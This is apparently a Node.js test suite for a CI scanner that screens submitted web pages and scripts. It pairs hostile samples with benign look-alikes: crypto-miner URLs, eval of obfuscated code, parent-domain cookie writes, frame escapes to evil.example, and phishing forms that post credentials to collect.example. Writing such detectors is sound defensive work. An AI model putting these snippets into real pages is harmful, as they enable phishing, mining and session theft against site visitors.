import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { scanFile, scanPath, scanFiles, describe, isScannable, RULES } from '../ci/scan-core.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const rules = (file, text) => scanFile(file, text).map(f => `${f.level}:${f.rule}`);

// Each rule: a malicious sample it must catch, and a benign look-alike it must leave alone.
const CASES = [
  ['miner', 'block',
    'const pool = "stratum+tcp://pool.example.com:3333";',
    'const stratum = layers.top; // the stratum of rock'],
  ['miner', 'block',
    '<script src="https://coinhive.com/lib/coinhive.min.js"></script><script>new CoinHive.Anonymous("k").start()</script>',
    '<p>The archive of hives: beehive, coin, loot box</p>'],
  ['miner', 'block',
    'import init, { cryptonight_hash } from "./cn.js";',
    'const night = "crypto night club";'],
  ['hidden-code', 'block',
    'eval(atob("YWxlcnQoMSk="));',
    'const decoded = atob(encodedLevel); JSON.parse(decoded);'],
  ['hidden-code', 'block',
    'new Function(unescape("%61%6c%65%72%74"))();',
    'const f = new Function("a", "b", "return a + b");'],
  ['hidden-code', 'block',
    '(0, eval)(String.fromCharCode(97, 108, 101, 114, 116));',
    'const ch = String.fromCharCode(65 + i); evaluate(ch);'],
  ['hidden-code', 'block',
    'eval(function(p,a,c,k,e,d){e=function(c){return c};return p}("0 1",2,2,"a|b".split("|"),0,{}))',
    'function pack(p, a, c) { return p + a + c; }'],
  ['hidden-code', 'block',
    `eval("${'var x=1;'.repeat(60)}")`,
    'eval("1 + 2"); retrieval("x".repeat(500));'],
  ['cookie-domain', 'block',
    'document.cookie = "session=x; path=/; domain=.limitcycle.ai";',
    'document.cookie = "muted=1; path=/; max-age=3600";'],
  ['cookie-domain', 'block',
    'const c = `t=${v}; domain=limitcycle.ai; path=/`;\nfunction set() { document.cookie = c; }',
    'const url = "https://x.test/?domain=a.b"; if (document.cookie === "") start();'],
  ['cookie-domain', 'block',
    'cookieStore.set({ name: "s", value: "x", domain: "limitcycle.ai" });',
    'scale.domain([0, 1]); const cfg = { domain: "x" };'],
  ['frame-escape', 'block',
    'top.location = "https://evil.example/";',
    'const top = rect.top; node.parent.location = here;'],
  ['frame-escape', 'block',
    'window.parent.location.href = "https://evil.example/";',
    'if (window.parent !== window) console.log("framed");'],
  ['frame-escape', 'block',
    'window.top.location.replace("https://evil.example/")',
    'const loc = window.location.href; tile.top.locationX = 3;'],
  ['phishing', 'block',
    '<form><input name="p" type="password" placeholder="GitHub password"></form>',
    '<input type="range" min="0" max="10"> <p>Your password is safe with no one</p>'],
  ['phishing', 'block',
    '<input name="cc" autocomplete="cc-number">',
    '<input name="name" autocomplete="off">'],
  ['phishing', 'block',
    'const cred = await navigator.credentials.get({ publicKey: opts });',
    'const credentials = { name: "Ada" }; navigator.vibrate(30);'],
  ['phishing', 'block',
    'await window.ethereum.request({ method: "eth_requestAccounts" });',
    'const ethos = "eth" + "_request";'],
  ['phishing', 'block',
    '<form action="https://collect.example/login" method="post"><input name="user"></form>',
    '<form onsubmit="return false"><button>Go</button></form>'],
  ['service-worker', 'warn',
    'navigator.serviceWorker.register("sw.js");',
    'if ("serviceWorker" in navigator) console.log("could cache");'],
  ['password-field', 'warn',
    'const i = document.createElement("input"); i.type = "password";',
    'const i = document.createElement("input"); i.type = "text"; // no password'],
  ['sign-in', 'warn',
    '<h1>Sign in with GitHub to claim your prize</h1>',
    '<p>Sign in to the party wifi first</p>'],
  ['sign-in', 'warn',
    '<label>Enter your seed phrase</label>',
    '<label>Enter a phrase for the others to draw</label>'],
  ['leaves-frame', 'warn',
    'button.onclick = () => { location.href = "https://example.com/win"; };',
    'button.onclick = () => { location.href = "#win"; location.reload(); };'],
  ['leaves-frame', 'warn',
    '<meta http-equiv="refresh" content="0; url=https://example.com/">',
    '<meta http-equiv="content-type" content="text/html; charset=utf-8">'],
  ['encoded-code', 'warn',
    'import("data:text/javascript;base64,YWxlcnQoMSk=");',
    'img.src = "data:image/png;base64,iVBORw0KGgo=";'],
  ['obfuscated', 'warn',
    Array.from({ length: 60 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=_0x4f2a[${i}];`).join(''),
    'const _0x = 3; const hex = 0x1a2b;'],
];

for (const [rule, level, bad, good] of CASES) {
  test(`${rule}: catches ${JSON.stringify(bad.slice(0, 50))}…, not the look-alike`, () => {
    const file = bad.trimStart().startsWith('<') ? 'library/p/index.html' : 'library/p/main.js';
    assert.ok(rules(file, bad).includes(`${level}:${rule}`), `should flag: ${bad}`);
    assert.deepEqual(rules(file, good), [], `should not flag: ${good}`);
  });
}

test('every rule has a test case', () => {
  const tested = new Set(CASES.map(c => c[0]));
  for (const r of RULES) if (r.id !== 'long-line') assert.ok(tested.has(r.id), `no case for ${r.id}`);
});

test('a long hand-written one-liner is a warning; built, vendored or data lines are not', () => {
  const code = 'let a=0;'.repeat(800);
  assert.deepEqual(rules('library/p/main.js', code), ['warn:long-line']);
  assert.deepEqual(rules('library/p/dist/assets/index-AbCd1234.js', code), []);
  assert.deepEqual(rules('library/p/game.min.js', code), []);
  assert.deepEqual(rules('library/p/main.js', `/*! lib v1 | MIT */\n${code}`), []);
  assert.deepEqual(rules('library/p/main.js', `${code}\n//# sourceMappingURL=main.js.map`), []);
  assert.deepEqual(rules('library/p/sprites.js', `export const S = "data:image/png;base64,${'A'.repeat(9000)}";`), []);
  assert.deepEqual(rules('library/p/level.js', `export const L = "${'0123456789'.repeat(800)}";`), []);
});

test('only pages, scripts and SVG are read', () => {
  assert.ok(isScannable('library/p/a.tsx') && isScannable('library/p/x.SVG') && isScannable('library/p/index.html'));
  assert.ok(!isScannable('library/p/thumb.png') && !isScannable('library/p/game.wasm') && !isScannable('library/p/notes.md'));
  assert.deepEqual(scanFile('library/p/readme.md', 'eval(atob("x"))'), []);
});

test('odd paths: control characters block; dotfiles, secrets and login-like pages warn', () => {
  assert.equal(scanPath('library/p/a\nb.js')[0].level, 'block');
  assert.deepEqual(scanPath('library/p/.gitignore').map(f => f.rule), ['dotfile']);
  assert.deepEqual(scanPath('library/p/.vite/cache.js').map(f => f.rule), ['dotfile']);
  assert.deepEqual(scanPath('library/p/.env').map(f => f.rule), ['secret-file']);
  assert.deepEqual(scanPath('library/p/login.html').map(f => f.rule), ['login-page']);
  assert.deepEqual(scanPath('library/p/sign-in.html').map(f => f.rule), ['login-page']);
  for (const ok of ['library/p/index.html', 'library/p/controller.html', 'library/p/author.html', 'library/p/accounts-tally.js', 'library/p/dist/index.html']) {
    assert.deepEqual(scanPath(ok), [], ok);
  }
});

test('findings name the file and line, and quote what matched', () => {
  const { blocks } = scanFiles([{ path: 'library/p/main.js', data: 'let a = 1;\n\nconst pool = "stratum+tcp://x:1";' }]);
  assert.equal(blocks.length, 1);
  assert.equal(blocks[0].line, 3);
  const line = describe(blocks[0]);
  assert.match(line, /^`library\/p\/main\.js:3` looks like a cryptocurrency miner \(`.*stratum\+tcp:\/\/x:1.*`\)\.$/);
});

test('nothing in library/ or engine/vendor/ trips a check', () => {
  const findings = [];
  const walk = (dir) => {
    for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
      const p = path.join(dir, ent.name);
      if (ent.isDirectory()) walk(p);
      else if (ent.isFile()) {
        const rel = path.relative(ROOT, p).split(path.sep).join('/');
        const asPiece = rel.startsWith('library/') ? rel : `library/vendor-test/${ent.name}`;
        findings.push(...scanPath(asPiece), ...scanFile(asPiece, fs.readFileSync(p)));
      }
    }
  };
  walk(path.join(ROOT, 'library'));
  walk(path.join(ROOT, 'engine', 'vendor'));
  assert.deepEqual(findings.map(describe), []);
});
